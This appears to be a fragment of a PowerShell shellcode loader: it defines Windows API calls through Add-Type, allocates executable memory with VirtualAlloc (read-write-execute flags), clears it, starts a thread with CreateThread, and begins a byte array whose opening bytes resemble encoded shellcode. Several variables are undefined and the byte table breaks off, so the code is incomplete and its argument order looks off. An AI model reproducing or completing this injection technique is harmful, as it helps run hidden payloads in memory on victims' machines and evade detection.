$n = Add-Type -MemberDefinition $sig -Name K -Namespace N -PassThru
$m = $n::VirtualAlloc(0, $size, 0x3000, 0x40)
$n::memset($m, 0, $size)
$n::CreateThread(0,0,$cb,$m,0,0)
$table = 0xd9,0x74,0x24,0x10,0x58
